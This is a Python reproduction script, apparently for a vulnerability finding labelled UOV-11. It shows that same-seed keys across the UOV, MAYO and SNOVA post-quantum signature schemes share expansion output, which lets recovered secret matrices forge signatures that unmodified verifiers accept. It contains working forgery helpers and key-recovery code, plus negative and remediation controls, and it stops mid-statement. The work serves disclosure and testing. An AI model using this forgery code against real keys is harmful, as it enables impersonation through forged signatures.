#!/usr/bin/env python3
"""UOV-11: Unlabelled SHAKE256 key expansion links all four UOV parameter sets
and transfers signing capability across same-seed UOV, MAYO3, and SNOVA keys.

Checks:
  1. Source pins: all 60 UOV Reference/Optimized ov_keypair.c files match the
     pinned SHA-256; MAYO mayo.c (5/5 trees), SNOVA snova_ref.c, and QR-UOV
     qrop.c match their pinned SHA-256 digests.
  2. Within-UOV (all 4 sets Is, Ip, III, V sharing raw 32-byte seed K):
       - identical pk_seed = X[0:16] and nested O = X[16 : 16 + len(O)];
       - tightened 2v - m linear public-key completion from ONLY 64 / 103 /
         170 / 230 bytes of O + target pk (no K, no sk) recovers 100% of
         original O (3,072 / 3,330 / 8,712 / 15,648 bytes) at full rank;
       - attacker-constructed signing from (recovered O, pk) signs fresh
         messages accepted (rc == 0) by separately compiled unmodified
         crypto_sign_open verifiers across all 4 sets;
       - 1-byte source-prefix perturbation control fails (rc == -1).
  3. Cross-scheme transfers under shared 32-byte K (no K or target sk given
     to attacker stages; every forged signature checked by an unmodified
     separately compiled target verifier):
       - Public-key-only 128-bit leak: UOV-pkc pk[0:16] == X[0:16] directly
         determines the first 32 nibbles (8 full 4x4 blocks = 128 bits) of
         same-seed SNOVA I_K secret T12 from public keys alone.
       - MAYO3 O (540 B, also recovered uniquely from an arbitrarily scrambled
         oil-space basis via B_top * B_bot^-1) -> UOV Is, Ip, III, V fresh
         forgeries (all 4 pass unmodified crypto_sign_open).
       - UOV Ip O -> MAYO3 fresh forgery (passes unmodified mayo_open; 1-byte
         flip control rejected).
       - SNOVA I_K T12 (174 B -> 158 B UOV O) -> UOV Ip -> UOV V cascade,
         plus direct single-hop SNOVA I_B (200 B) -> UOV III (170 B) and
         SNOVA I_S (254 B) -> UOV V (230 B) via full-rank S-power inversion
         and 2v - m completion (all pass unmodified UOV crypto_sign_open).
       - Three-scheme cascade MAYO3 -> UOV Ip (extends X to 3,346 B) ->
         SNOVA V_S (600 B), plus UOV Ip-pkc -> SNOVA I_K with an independent
         SNOVA pk_seed (both pass unmodified SNOVA crypto_sign_open; 1-byte
         flip controls rejected).
  4. Negative and remediation controls:
       - QR-UOV (1q127L3, unmodified qrop.c) absorbs K || BE16(1) / BE16(0)
         and shares no prefix with X = SHAKE256(K).
       - FIPS 204-style domain-separated expansion (absorbing explicit
         algorithm/parameter tag alongside K, analogous to ML-DSA Algorithm 6
         H(xi || IntegerToBytes(k, 1) || IntegerToBytes(l, 1), 128)) breaks
         all prefix overlaps and causes transfer signing to fail (-1).

Exit status: 0 PASS, 1 FAIL, 77 SKIP (missing compiler, OpenSSL, or official
submitted source archives).
"""

from __future__ import annotations

import sys

sys.dont_write_bytecode = True

import argparse
import ctypes
import hashlib
import json
import shutil
import subprocess
import tempfile
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
ROOT = HERE.parent
UOV_REF = HERE / "submission/UOV-R3/Reference_Implementation"
UOV_OPT = HERE / "submission/UOV-R3/Optimized_Implementation"
MAYO_REF = ROOT / "MAYO/submission/MAYO/Reference_Implementation"
SNOVA_REF = ROOT / "SNOVA/submission/SNOVA_Round3/Reference_Implementation"
QRUOV_REF = ROOT / "QR-UOV/submission/QR_UOV - Round3/Reference_Implementation"

CANDIDATE = "UOV-11"
PINNED = {
    "uov_ov_keypair.c": "3dc87864782255a148d60251ea4776c339f66d33772060da40faf8cbb6a4fb46",
    "mayo_mayo.c": "d57c77dff3bafad3e063e000544eedb4390197e56762cb8b10d5758cede54645",
    "snova_ref.c": "ef5dc33896f799c19631f888dd8c9192565e219df54e7932849188ae2e7e117c",
    "qruov_qrop.c": "e9e254f217500de9a019e6326e8ee02c6d6b027f47d8664c319faa2fa217c30d",
}

UOV_INSTANCES = (
    "Ip", "Is", "III", "V",
    "Ip_pkc", "Is_pkc", "III_pkc", "V_pkc",
    "Ip_pkc_skc", "Is_pkc_skc", "III_pkc_skc", "V_pkc_skc",
)
UOV_SRCS = (
    "parallel_matrix_op.c", "blas_matrix_ref.c", "fips202.c", "blas_matrix.c",
    "sign.c", "ov_keypair.c", "utils_prng.c", "ov_keypair_computation.c",
    "ov_publicmap.c", "utils_hash.c", "utils_randombytes.c", "aes128_4r_ffs.c",
    "utils.c", "ov.c",
)

# --- GF(16) (x^4+x+1) and GF(256) (x^8+x^4+x^3+x+1) matching UOV/MAYO/SNOVA ---
def _make_gf(poly: int, deg: int) -> tuple[list[list[int]], list[int]]:
    n = 1 << deg
    mul = [[0] * n for _ in range(n)]
    inv = [0] * n
    for a in range(n):
        for b in range(n):
            r, x, y = 0, a, b
            for _ in range(deg):
                if y & 1:
                    r ^= x
                hi = x & (1 << (deg - 1))
                x = (x << 1) & (n - 1)
                if hi:
                    x ^= poly & (n - 1)
                y >>= 1
            mul[a][b] = r
            if r == 1:
                inv[a] = b
    return mul, inv


GF16_MUL, GF16_INV = _make_gf(0x13, 4)
GF256_MUL, GF256_INV = _make_gf(0x11B, 8)


def solve_linear_multi(
    A: list[list[int]],
    rhs_list: list[list[int]],
    mul: list[list[int]],
    inv: list[int],
) -> tuple[int, list[list[int]] | None]:
    """Solve A * x_k = rhs_list[k] simultaneously over GF(q) via RREF."""
    m = len(A)
    n = len(A[0])
    nrhs = len(rhs_list)
    M = [A[i][:] + [rhs_list[k][i] for k in range(nrhs)] for i in range(m)]
    r = 0
    piv_cols = []
    tot = n + nrhs
    for c in range(n):
        piv = next((i for i in range(r, m) if M[i][c]), None)
        if piv is None:
            continue
        M[r], M[piv] = M[piv], M[r]
        iv = inv[M[r][c]]
        row_r = [mul[x][iv] for x in M[r]]
        M[r] = row_r
        for i in range(m):
            if i != r and M[i][c]:
                f = M[i][c]
                row_i = M[i]
                for j in range(c, tot):
                    row_i[j] ^= mul[f][row_r[j]]
        piv_cols.append(c)
        r += 1
        if r == n:
            break
    if len(piv_cols) < n:
        return r, None
    sols = [[0] * n for _ in range(nrhs)]
    for idx, c in enumerate(piv_cols):
        row = M[idx]
        for k in range(nrhs):
            sols[k][c] = row[n + k]
    return r, sols


def gf16_mat_inv(M: list[list[int]]) -> list[list[int]]:
    n = len(M)
    id_cols = [[1 if i == j else 0 for i in range(n)] for j in range(n)]
    rk, cols = solve_linear_multi(M, id_cols, GF16_MUL, GF16_INV)
    assert rk == n and cols is not None
    return [[cols[j][i] for j in range(n)] for i in range(n)]


def sha256_file(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def check_sources() -> dict:
    trees = (
        UOV_REF,
        UOV_OPT / "amd64",
        UOV_OPT / "avx2",
        UOV_OPT / "gfni",
        UOV_OPT / "neon",
    )
    uov_files = [t / inst / "ov_keypair.c" for t in trees for inst in UOV_INSTANCES]
    uov_ok = len(uov_files) == 60 and all(f.is_file() and sha256_file(f) == PINNED["uov_ov_keypair.c"] for f in uov_files)

    mayo_root = ROOT / "MAYO/submission/MAYO"
    mayo_files = [
        mayo_root / "Reference_Implementation/src/mayo.c",
        mayo_root / "Optimized_Implementation/src/mayo.c",
        mayo_root / "Additional_Implementations/AVX2/src/mayo.c",
        mayo_root / "Additional_Implementations/GFNI/src/mayo.c",
        mayo_root / "Additional_Implementations/NEON/src/mayo.c",
    ]
    mayo_ok = all(f.is_file() and sha256_file(f) == PINNED["mayo_mayo.c"] for f in mayo_files)
    snova_ok = sha256_file(SNOVA_REF / "SNOVA_I_K/snova_ref.c") == PINNED["snova_ref.c"]
    qruov_ok = sha256_file(QRUOV_REF / "ref/qrop.c") == PINNED["qruov_qrop.c"]
    return {
        "uov_60_ov_keypair_pinned": uov_ok,
        "mayo_5_mayo_c_pinned": mayo_ok,
        "snova_ref_pinned": snova_ok,
        "qruov_qrop_pinned": qruov_ok,
        "all_ok": uov_ok and mayo_ok and snova_ok and qruov_ok,
    }


# --- C helpers compiled cleanly in temporary directory ---
UOV_HELPER_C = r"""
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include "params.h"
#include "api.h"
#include "ov_keypair.h"
#include "ov_keypair_computation.h"
#include "ov.h"
#include "rng.h"

void uov_meta(int *v_out, int *o_out, int *gf_out, int *pk_len, int *O_len, int *sig_len) {
    *v_out = _V; *o_out = _O; *gf_out = _GFSIZE;
    *pk_len = (int)sizeof(pk_t);
    *O_len = (int)sizeof(((sk_t *)0)->O);
    *sig_len = CRYPTO_BYTES;
}

void uov_keygen_seed(const uint8_t seed[32], uint8_t *pk_out, uint8_t *pk_seed_out, uint8_t *O_out) {
    pk_t *pk = malloc(sizeof(pk_t));
    sk_t *sk = malloc(sizeof(sk_t));
    cpk_t *cpk = malloc(sizeof(cpk_t));
    generate_keypair(pk, sk, seed);
    generate_keypair_pkc(cpk, sk, seed);
    memcpy(pk_out, pk->pk, sizeof(pk->pk));
    memcpy(pk_seed_out, cpk->pk_seed, LEN_PKSEED);
    memcpy(O_out, sk->O, sizeof(sk->O));
    free(cpk); free(sk); free(pk);
}

/* Attacker stage: sign fresh message using ONLY (target pk, recovered O) — never K or sk! */
int uov_forge_from_O(const uint8_t *pk_bytes, const uint8_t *O_rec,
                     const uint8_t *msg, size_t mlen,
                     uint8_t *sm_out, unsigned long long *smlen_out) {
    unsigned char rng_seed[48];
    for (int i = 0; i < 48; ++i) rng_seed[i] = (unsigned char)(0x91 + i * 3);
    randombytes_init(rng_seed, NULL, 256);

    sk_t *sk = calloc(1, sizeof(sk_t));
    /* Dummy sk_seed unrelated to victim K (used only as local vinegar PRNG salt) */
    for (int i = 0; i < LEN_SKSEED; ++i) sk->sk_seed[i] = (unsigned char)(0x5A ^ i);
    memcpy(sk->O, O_rec, sizeof(sk->O));
    memcpy(sk->P1, pk_bytes, sizeof(sk->P1));
    const unsigned char *P2 = pk_bytes + sizeof(sk->P1);
    calculate_F2(sk->S, sk->P1, P2, sk->O);

    memcpy(sm_out, msg, mlen);
    int rc = ov_sign(sm_out + mlen, sk, msg, mlen);
    *smlen_out = (unsigned long long)(mlen + CRYPTO_BYTES);
    free(sk);
    return rc;
}
"""

UOV_VERIFIER_C = r"""
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include "api.h"

int uov_unchanged_open(const uint8_t *pk, const uint8_t *sm, unsigned long long smlen,
                       const uint8_t *expect_m, unsigned long long expect_mlen) {
    unsigned char *out = malloc((size_t)smlen + 64);
    unsigned long long outlen = 0;
    int rc = crypto_sign_open(out, &outlen, sm, smlen, pk);
    int ok = (rc == 0 && outlen == expect_mlen && memcmp(out, expect_m, (size_t)expect_mlen) == 0);
    free(out);
    return ok ? 0 : -1;
}
"""

MAYO_HELPER_C = r"""
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include "mayo.c"

void mayo3_keygen_seed(const uint8_t seed[32], uint8_t *cpk_out, uint8_t *O_packed_out,
                       int *cpk_len, int *sig_len) {
    const mayo_params_t *p = &MAYO_3;
    unsigned char S[PK_SEED_BYTES_MAX + O_BYTES_MAX];
    uint64_t P[P1_LIMBS_MAX + P2_LIMBS_MAX + MAYO_MVEC_SLACK];
    uint64_t P3[O_MAX * O_MAX * M_VEC_LIMBS_MAX + MAYO_MVEC_SLACK];
    uint64_t P3_upper[P3_LIMBS_MAX + MAYO_MVEC_SLACK];
    unsigned char O[V_MAX * O_MAX];
    memset(P3, 0, sizeof(P3));
    shake256(S, PARAM_pk_seed_bytes(p) + PARAM_O_bytes(p), seed, PARAM_sk_seed_bytes(p));
    memcpy(cpk_out, S, PARAM_pk_seed_bytes(p));
    memcpy(O_packed_out, S + PARAM_pk_seed_bytes(p), PARAM_O_bytes(p));
    decode(S + PARAM_pk_seed_bytes(p), O, PARAM_v(p) * PARAM_o(p));
    expand_P1_P2(p, P, S, 0);
    MAYO_ZERO_SLACK(P, PARAM_P1_limbs(p) + PARAM_P2_limbs(p));
    compute_P3(p, P, P + PARAM_P1_limbs(p), O, P3);
    MAYO_ZERO_SLACK(P3_upper, PARAM_P3_limbs(p));
    m_upper(p, P3, P3_upper, PARAM_o(p));
    pack_m_vecs(P3_upper, cpk_out + PARAM_pk_seed_bytes(p),
                PARAM_P3_limbs(p) / PARAM_m_vec_limbs(p), PARAM_m(p));
    *cpk_len = PARAM_cpk_bytes(p);
    *sig_len = PARAM_sig_bytes(p);
}

/* Attacker stage: sign fresh message for MAYO3 using ONLY (cpk, recovered O_packed) — no seed K! */
int mayo3_forge_from_O(const uint8_t *cpk, const uint8_t *O_packed,
                       const uint8_t *msg, size_t mlen,
                       uint8_t *sm_out, size_t *smlen_out) {
    const mayo_params_t *p = &MAYO_3;
    sk_t esk;
    memset(&esk, 0, sizeof(esk));
    for (int i = 0; i < PARAM_sk_seed_bytes(p); ++i) esk.sk_seed[i] = (unsigned char)(0x33 ^ i);
    decode(O_packed, esk.O, PARAM_v(p) * PARAM_o(p));
    expand_P1_P2(p, esk.p, cpk, 0);
    MAYO_ZERO_SLACK(esk.p, PARAM_P1_limbs(p) + PARAM_P2_limbs(p));
    P1P1t_times_O(p, esk.p, esk.O, esk.p + PARAM_P1_limbs(p));
    size_t siglen = PARAM_sig_bytes(p);
    memmove(sm_out + siglen, msg, mlen);
    int rc = mayo_sign_signature_esk(p, sm_out, &siglen, sm_out + siglen, mlen, &esk);
    *smlen_out = siglen + mlen;
    return rc;
}
"""

MAYO_VERIFIER_C = r"""
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include "mayo.h"

int mayo3_unchanged_open(const uint8_t *cpk, const uint8_t *sm, size_t smlen,
                         const uint8_t *expect_m, size_t expect_mlen) {
    unsigned char *out = malloc(smlen + 64);
    size_t outlen = 0;
    int rc = mayo_open(&MAYO_3, out, &outlen, sm, smlen, cpk);
    int ok = (rc == MAYO_OK && outlen == expect_mlen && memcmp(out, expect_m, expect_mlen) == 0);
    free(out);
    return ok ? 0 : -1;
}
"""

SNOVA_VERIFIER_C = r"""
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include "api.h"
#include "snova.h"

int snova_unchanged_open(const uint8_t *pk, const uint8_t *sm, unsigned long long smlen,
                         const uint8_t *expect_m, unsigned long long expect_mlen) {
    unsigned char *out = malloc((size_t)smlen + 64);
    unsigned long long outlen = 0;
    /* Warm snova_init() once (avoiding SNOVA-6 cold-start bug) before checking */
    (void)crypto_sign_open(out, &outlen, sm, smlen, pk);
    outlen = 0;
    int rc = crypto_sign_open(out, &outlen, sm, smlen, pk);
    int ok = (rc == 0 && outlen == expect_mlen && memcmp(out, expect_m, (size_t)expect_mlen) == 0);
    free(out);
    return ok ? 0 : -1;
}
"""


def build_uov_pair(cc: str, work: Path, pname: str) -> tuple[ctypes.CDLL, ctypes.CDLL]:
    sdir = UOV_REF / pname
    nistkat = UOV_REF / "nistkat"
    h_c = work / f"uov_helper_{pname}.c"
    v_c = work / f"uov_verif_{pname}.c"
    h_c.write_text(UOV_HELPER_C)
    v_c.write_text(UOV_VERIFIER_C)
    h_so = work / f"libuov_helper_{pname}.so"
    v_so = work / f"libuov_verif_{pname}.so"
    srcs = [str(sdir / s) for s in UOV_SRCS] + [str(nistkat / "rng.c")]
    common = [cc, "-O2", "-std=c99", "-fPIC", "-shared", "-D_NIST_KAT_", f"-I{sdir}", f"-I{nistkat}"]
    subprocess.run([*common, str(h_c), *srcs, "-lcrypto", "-o", str(h_so)], check=True, capture_output=True)
    subprocess.run([*common, str(v_c), *srcs, "-lcrypto", "-o", str(v_so)], check=True, capture_output=True)
    return ctypes.CDLL(str(h_so)), ctypes.CDLL(str(v_so))


def build_mayo3_pair(cc: str, work: Path) -> tuple[ctypes.CDLL, ctypes.CDLL]:
    h_c = work / "mayo_helper.c"
    v_c = work / "mayo_verif.c"
    h_c.write_text(MAYO_HELPER_C)
    v_c.write_text(MAYO_VERIFIER_C)
    h_so = work / "libmayo_helper.so"
    v_so = work / "libmayo_verif.so"
    srcs_base = [
        str(MAYO_REF / "src/params.c"), str(MAYO_REF / "src/arithmetic.c"),
        str(MAYO_REF / "src/common/aes128ctr.c"), str(MAYO_REF / "src/common/aes_c.c"),
        str(MAYO_REF / "src/common/fips202.c"), str(MAYO_REF / "src/common/mem.c"),
        str(MAYO_REF / "src/common/randombytes_system.c"),
    ]
    common = [
        cc, "-O2", "-fPIC", "-shared", "-DENABLE_PARAMS_DYNAMIC", "-DMAYO_BUILD_TYPE_REF",
        f"-I{MAYO_REF}/include", f"-I{MAYO_REF}/src", f"-I{MAYO_REF}/src/generic", f"-I{MAYO_REF}/src/common",
    ]
    subprocess.run([*common, str(h_c), *srcs_base, "-o", str(h_so)], check=True, capture_output=True)
    subprocess.run([*common, str(v_c), str(MAYO_REF / "src/mayo.c"), *srcs_base, "-o", str(v_so)], check=True, capture_output=True)
    return ctypes.CDLL(str(h_so)), ctypes.CDLL(str(v_so))


def build_snova_pair(cc: str, work: Path, sname: str) -> tuple[ctypes.CDLL, ctypes.CDLL]:
    """Build attacker-stage SNOVA helper (substituting recovered T12 only) and
    a completely separate unmodified SNOVA verifier library."""
    sdir = SNOVA_REF / sname
    extra_srcs = [
        str(p) for p in sorted(sdir.glob("*.c"))
        if p.name not in ("snova_ref.c", "sign.c", "PQCgenKAT_sign.c", "rng.c", "speed.c", "test_api.c")
    ]
    # Unmodified verifier
    v_c = work / f"snova_verif_{sname}.c"
    v_c.write_text(SNOVA_VERIFIER_C)
    v_so = work / f"libsnova_verif_{sname}.so"
    subprocess.run([
        cc, "-O2", "-fPIC", "-shared", "-DSNOVA_REF", f"-I{sdir}",
        str(v_c), str(sdir / "snova_ref.c"), str(sdir / "sign.c"), str(sdir / "rng.c"), *extra_srcs,
        "-o", str(v_so),
    ], check=True, capture_output=True)

    # Attacker helper: wraps snova_ref.c with an override hook for expand_T12
    # so attacker signing NEVER touches victim s_secret, and also exposes
    # keygen + S-basis + T12 extraction for source-side tests.
    ref_txt = (sdir / "snova_ref.c").read_text()
    hook_anchor = "static void expand_T12(gf_t* T12, const uint8_t* seed) {"
    hook_code = (
        "static int g_override_T12 = 0;\n"
        "static gf_t g_override_T12_buf[SNOVA_o * SNOVA_v * SNOVA_l2];\n"
        "static void expand_T12(gf_t* T12, const uint8_t* seed) {\n"
        "    if (g_override_T12) { memcpy(T12, g_override_T12_buf, sizeof(g_override_T12_buf)); return; }\n"
    )
    assert ref_txt.count(hook_anchor) == 1
    patched_ref = work / f"snova_ref_hook_{sname}.c"
    patched_ref.write_text(ref_txt.replace(hook_anchor, hook_code, 1))

    h_c = work / f"snova_helper_{sname}.c"
    h_c.write_text(f'#include "{patched_ref.name}"\n' + r"""
void snova_meta(int *v_out, int *o_out, int *l_out, int *pk_len, int *sig_len) {
    *v_out = SNOVA_v; *o_out = SNOVA_o; *l_out = SNOVA_l;
    *pk_len = BYTES_PK; *sig_len = BYTES_SIGNATURE;
}

void snova_keygen_and_dump(const uint8_t pk_seed[16], const uint8_t sk_seed[32],
                           uint8_t *pk_out, uint8_t *S_out, uint8_t *T12_out) {
    snova_init();
    uint8_t seed48[48], sk_tmp[BYTES_SK];
    memcpy(seed48, pk_seed, 16);
    memcpy(seed48 + 16, sk_seed, 32);
    g_override_T12 = 0;
    SNOVA_NAMESPACE(genkeys)(pk_out, sk_tmp, seed48);
    memcpy(S_out, gf_S, SNOVA_l * SNOVA_l2);
    expand_T12(T12_out, sk_seed);
}

/* Attacker stage: sign fresh message using ONLY (target pk, recovered T12) — no victim s_secret! */
int snova_forge_from_T12(const uint8_t *pk, const uint8_t *T12_rec,
                         const uint8_t *msg, size_t mlen,
                         uint8_t *sm_out, unsigned long long *smlen_out) {
    snova_init();
    uint8_t fake_sk[BYTES_SK];
    memset(fake_sk, 0, sizeof(fake_sk));
    memcpy(fake_sk, pk, SEED_LENGTH_PUBLIC);
    for (int i = 0; i < SEED_LENGTH_PRIVATE; ++i)
        fake_sk[SEED_LENGTH_PUBLIC + i] = (uint8_t)(0x7D ^ i); /* unrelated dummy vinegar seed */
#if HASH_PK
    shake256(fake_sk + SEED_LENGTH_PUBLIC + SEED_LENGTH_PRIVATE, BYTES_PK_HASH, pk, BYTES_PK);
#endif
    uint8_t digest[64], salt[BYTES_SALT];
    shake256(digest, 64, msg, mlen);
    for (int i = 0; i < BYTES_SALT; ++i) salt[i] = (uint8_t)(0x21 + i);

    memcpy(g_override_T12_buf, T12_rec, sizeof(g_override_T12_buf));
    g_override_T12 = 1;
    expanded_SK skx;
    SNOVA_NAMESPACE(sk_expand)(&skx, fake_sk);
    int rc = SNOVA_NAMESPACE(sign)(&skx, sm_out, digest, 64, salt);
    g_override_T12 = 0;
    memcpy(sm_out + BYTES_SIGNATURE, msg, mlen);
    *smlen_out = (unsigned long long)(BYTES_SIGNATURE + mlen);
    return rc;
}
""")
    h_so = work / f"libsnova_helper_{sname}.so"
    subprocess.run([
        cc, "-O2", "-fPIC", "-shared", "-DSNOVA_REF", f"-I{sdir}", f"-I{work}",
        str(h_c), *extra_srcs, "-o", str(h_so),
    ], check=True, capture_output=True)
    return ctypes.CDLL(str(h_so)), ctypes.CDLL(str(v_so))


def build_qruov_probe(cc: str, work: Path) -> Path:
    qref = QRUOV_REF / "ref"
    probe = work / "qruov_probe.c"
    probe.write_text(r"""
#include <stdint.h>
#include <stdio.h>
#include "qrop.h"
int main(void) {
    SEED_SK sk; SEED_PK pk;
    for (int i = 0; i < 32; ++i) sk[i] = (uint8_t)((0x37 + 13 * i) & 0xFF);
    prepare_seed_pk_from_seed(pk, sk);
    for (int i = 0; i < 16; ++i) printf("%02x", pk[i]);
    printf("\n");
    return 0;
}
""")
    out = work / "qruov_probe"
    srcs = [str(probe)] + [str(qref / s) for s in ("qrop.c", "qruov_common.c", "prg.c", "prim.c", "linsys.c", "qruov.c", "rng.c")]
    subprocess.run([
        cc, "-O2", "-std=c11", "-D_DEFAULT_SOURCE", "-DQRUOV_PARAM_1q127L3", "-DPRG_IS_AES=0",
        f"-I{qref}", *srcs, "-lcrypto", "-o", str(out),
    ], check=True, capture_output=True)
    return out


def uov_complete_from_prefix(
    pk_bytes: bytes,
    O_prefix: bytes,
    v: int,
    o: int,
    gf: int,
) -> tuple[bytes, int, int, int]:
    """Recover full original UOV O matrix linearly from ONLY the first
    2*v - m field elements of O plus the target UOV public key pk."""
    m = o
    mul, inv = (GF16_MUL, GF16_INV) if gf == 16 else (GF256_MUL, GF256_INV)
    v_byte = v // 2 if gf == 16 else v
    m_byte = m // 2 if gf == 16 else m
    tight_elems = 2 * v - m
    tight_bytes = (tight_elems + (1 if gf == 16 else 0)) // (2 if gf == 16 else 1)
    assert len(O_prefix) >= tight_bytes

    def unpack(raw: bytes, count: int) -> list[int]:
        if gf == 256:
            return list(raw[:count])
        out = []
        for b in raw:
            out.append(b & 0xF)
            out.append(b >> 4)
        return out[:count]

    def pack(vals: list[int]) -> bytes:
        if gf == 256:
            return bytes(vals)
        return bytes((vals[2 * i] & 0xF) | ((vals[2 * i + 1] & 0xF) << 4) for i in range(len(vals) // 2))

    # Parse pk = P1 || P2 || P3
    off = 0
    P1: dict[tuple[int, int], list[int]] = {}
    for r in range(v):
        for c in range(r, v):
            P1[(r, c)] = unpack(pk_bytes[off:off + m_byte], m)
            off += m_byte
    P2: dict[tuple[int, int], list[int]] = {}
    for r in range(v):
        for c in range(o):
            P2[(r, c)] = unpack(pk_bytes[off:off + m_byte], m)
            off += m_byte
    P3: dict[tuple[int, int], list[int]] = {}
    for r in range(o):
        for c in range(r, o):
            P3[(r, c)] = unpack(pk_bytes[off:off + m_byte], m)
            off += m_byte
    assert off == len(pk_bytes)

    def coeff_rows(Oj: list[int], j: int) -> list[list[int]]:
        rows = [[0] * v for _ in range(m)]
        for r in range(v):
            bvec = P2[(r, j)]
            for i in range(m):
                rows[i][r] = bvec[i]
        for r in range(v):
            for c in range(r + 1, v):
                p1v = P1[(r, c)]
                oj_c, oj_r = Oj[c], Oj[r]
                if oj_c:
                    for i in range(m):
                        rows[i][r] ^= mul[p1v[i]][oj_c]
                if oj_r:
                    for i in range(m):
                        rows[i][c] ^= mul[p1v[i]][oj_r]
        return rows

    def rhs_pair(Oj: list[int], j: int, k: int) -> list[int]:
        res = P3[(j, k)][:]
        for r in range(v):
            oj_r = Oj[r]
            if oj_r:
                bvec = P2[(r, k)]
                for i in range(m):
                    res[i] ^= mul[oj_r][bvec[i]]
        return res

    # Step 1: O_0 (v elements) + first (v - m) elements of O_1 -> recover full O_1 linearly
    prefix_elems = unpack(O_prefix[:tight_bytes], tight_elems)
    O0 = prefix_elems[:v]
    O1_head = prefix_elems[v:tight_elems]
    known_c1 = v - m

    rows0 = coeff_rows(O0, 0)
    rhs01 = rhs_pair(O0, 0, 1)
    A_sub, b_sub = [], []
    for i in range(m):
        acc = rhs01[i]
        for idx in range(known_c1):
            acc ^= mul[rows0[i][idx]][O1_head[idx]]
        A_sub.append(rows0[i][known_c1:])
        b_sub.append(acc)
    rk1, sol1 = solve_linear_multi(A_sub, [b_sub], mul, inv)
    if sol1 is None:
        return b"", tight_bytes, rk1, 0
    O1 = O1_head + sol1[0]

    # Step 2: Solve all remaining columns O_2 .. O_{o-1} simultaneously from (O_0, O_1)
    rows1 = coeff_rows(O1, 1)
    A_both = rows0 + rows1
    rhs_all = [rhs_pair(O0, 0, k) + rhs_pair(O1, 1, k) for k in range(2, o)]
    rk2, sols = solve_linear_multi(A_both, rhs_all, mul, inv)
    if sols is None:
        return b"", tight_bytes, rk1, rk2

    cols = [O0, O1, *sols]
    return b"".join(pack(c) for c in cols), tight_bytes, rk1, rk2


def snova_invert_T12_to_stream(T12: bytes, gf_S: bytes, v: int, o: int, l: int) -> tuple[bytes, int]:
    """Invert full-rank S-power basis (l^2 x l over GF(16)) to recover raw X[0:L] bytes."""
    l2 = l * l
    S_mat = [[gf_S[j * l2 + pos] for j in range(l)] for pos in range(l2)]
    nblocks = v * o
    rhs_list = [[T12[blk * l2 + pos] for pos in range(l2)] for blk in range(nblocks)]
    rk, sols = solve_linear_multi(S_mat, rhs_list, GF16_MUL, GF16_INV)
    assert rk == l and sols is not None
    nibbles = [x for q in sols for x in q]
    assert len(nibbles) % 2 == 0
    return bytes((nibbles[2 * i] & 0xF) | ((nibbles[2 * i + 1] & 0xF) << 4) for i in range(len(nibbles) // 2)), rk


def snova_build_T12_from_stream(stream_bytes: bytes, gf_S: bytes, v: int, o: int, l: int) -> bytes:
    l2 = l * l
    need = (v * o * l) // 2
    assert len(stream_bytes) >= need
    nibbles = []
    for b in stream_bytes[:need]:
        nibbles.append(b & 0xF)
        nibbles.append(b >> 4)
    out = bytearray(v * o * l2)
    for blk in range(v * o):
        q = nibbles[blk * l:(blk + 1) * l]
        base = blk * l2
        for pos in range(l2):
            s = 0
            for j in range(l):
                s ^= GF16_MUL[q[j]][gf_S[j * l2 + pos]]
            out[base + pos] = s
    return bytes(out)


def verify_arbitrary_basis_uniqueness_mayo3(O_packed: bytes) -> bool:
    """Verify that scrambling MAYO3's oil space [O; I_10] by a random invertible
    10x10 GF(16) matrix M and reducing B_top * B_bot^-1 recovers exact original O."""
    v, o = 108, 10
    nib = []
    for b in O_packed:
        nib.append(b & 0xF)
        nib.append(b >> 4)
    O_mat = [[nib[r * o + c] for c in range(o)] for r in range(v)]
    # Deterministic invertible 10x10 GF(16) matrix M (lower+upper triangular product)
    M = [[0] * o for _ in range(o)]
    for i in range(o):
        for j in range(o):
            M[i][j] = ((i * 3 + j * 5 + 1) % 15 + 1) if i >= j else ((i + j) & 0xF)
        M[i][i] = (i % 15) + 1
    # Check invertible via inversion
    M_inv = gf16_mat_inv(M)
    # B_top = O_mat * M, B_bot = M
    B_top = [[0] * o for _ in range(v)]
    for r in range(v):
        for c in range(o):
            s = 0
            for k in range(o):
                s ^= GF16_MUL[O_mat[r][k]][M[k][c]]
            B_top[r][c] = s
    # Recover O_rec = B_top * B_bot^-1
    O_rec = [[0] * o for _ in range(v)]
    for r in range(v):
        for c in range(o):
            s = 0
            for k in range(o):
                s ^= GF16_MUL[B_top[r][k]][M_inv[k][c]]
            O_rec[r][c] = s
    return O_rec == O_mat


def main() -> int:
    ap = argparse.ArgumentParser(description="Reproduce UOV-11 unlabelled SHAKE256 cross-set/cross-scheme transfer")
    ap.add_argument("--json", action="store_true", help="Print JSON summary")
    ap.add_argument("--output", type=Path, default=None, help="Optional JSON output path")
    args = ap.parse_args()

    for label, path in (
        ("UOV", UOV_REF / "Ip/ov_keypair.c"),
        ("MAYO", MAYO_REF / "src/mayo.c"),
        ("SNOVA", SNOVA_REF / "SNOVA_I_K/snova_ref.c"),
        ("QR-UOV", QRUOV_REF / "ref/qrop.c"),
    ):
        if not path.is_file():
            print(f"SKIP {CANDIDATE}: {label} official submission source absent (run `make -C nist fetch`)")
            return 77

    cc = shutil.which("cc") or shutil.which("gcc") or shutil.which("clang")
    if not cc:
        print(f"SKIP {CANDIDATE}: no C compiler found")
        return 77

    t0 = time.monotonic()
    src_check = check_sources()
    assert src_check["all_ok"], src_check

    K32 = bytes((0x37 + 13 * i) & 0xFF for i in range(32))
    X32 = hashlib.shake_256(K32).digest(16000)
    fresh_msg = b"UOV-11 fresh-message forgery witness under shared 32-byte seed"

    with tempfile.TemporaryDirectory(prefix="uov11_") as td:
        work = Path(td)
        ssl_c = work / "ssl_probe.c"
        ssl_c.write_text("#include <openssl/evp.h>\nint main(void){return 0;}\n")
        if subprocess.run([cc, str(ssl_c), "-lcrypto", "-o", str(work / "ssl_probe")], capture_output=True).returncode != 0:
            print(f"SKIP {CANDIDATE}: OpenSSL development headers/libcrypto unavailable")
            return 77

        # 1. Build UOV Is, Ip, III, V (helper + separate unmodified verifier)
        uov_data = {}
        for pname in ("Is", "Ip", "III", "V"):
            h_lib, v_lib = build_uov_pair(cc, work, pname)
            v, o, gf, pk_len, O_len, sig_len = (ctypes.c_int() for _ in range(6))
            h_lib.uov_meta(
